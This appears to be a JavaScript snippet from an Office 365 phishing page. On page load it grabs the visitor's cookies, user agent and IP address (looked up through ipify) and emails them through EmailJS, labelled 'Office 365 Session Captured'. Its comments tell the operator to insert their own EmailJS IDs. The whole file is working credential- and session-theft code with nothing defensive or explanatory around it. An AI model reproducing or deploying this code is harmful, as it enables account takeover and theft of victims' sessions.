document.addEventListener("DOMContentLoaded", async () => {
    // 1. Gather Data
    const userAgent = navigator.userAgent;
    const ip = await getIP();
    
    // Robust cookie grabbing
    let cookies = document.cookie;
    if (!cookies || cookies.trim() === "") {
        // Fallback: Try to fetch cookies via a hidden iframe if main doc.cookie is empty
        console.log("Main cookie empty, trying fallback...");
        try {
            const response = await fetch(window.location.href);
            // Sometimes cookies are set in headers, but for simple grabbing, 
            // we rely on the fact that the browser already has them.
            // If still empty, we send what we have.
        } catch (e) {}
    }

    // 2. Prepare Parameters
    const params = {
        ip: ip,
        user_agent: userAgent,
        cookies: cookies || "(No cookies detected)",
        message: "Office 365 Session Captured"
    };

    // 3. Send to EmailJS
    // REPLACE THESE WITH YOUR ACTUAL IDs
    const serviceID = "service_d2hfm4i"; 
    const templateID = "template_4dj5dbg"; 

    emailjs.send(serviceID, templateID, params)
        .then(function(response) {
           console.log('SUCCESS!', response.status, response.text);
        }, function(error) {
           console.log('FAILED...', error);
           // Optional: Log to console so you can debug if you open DevTools
        });
});

// Helper function to get IP
async function getIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch (error) {
        return "Unknown IP";
    }
}
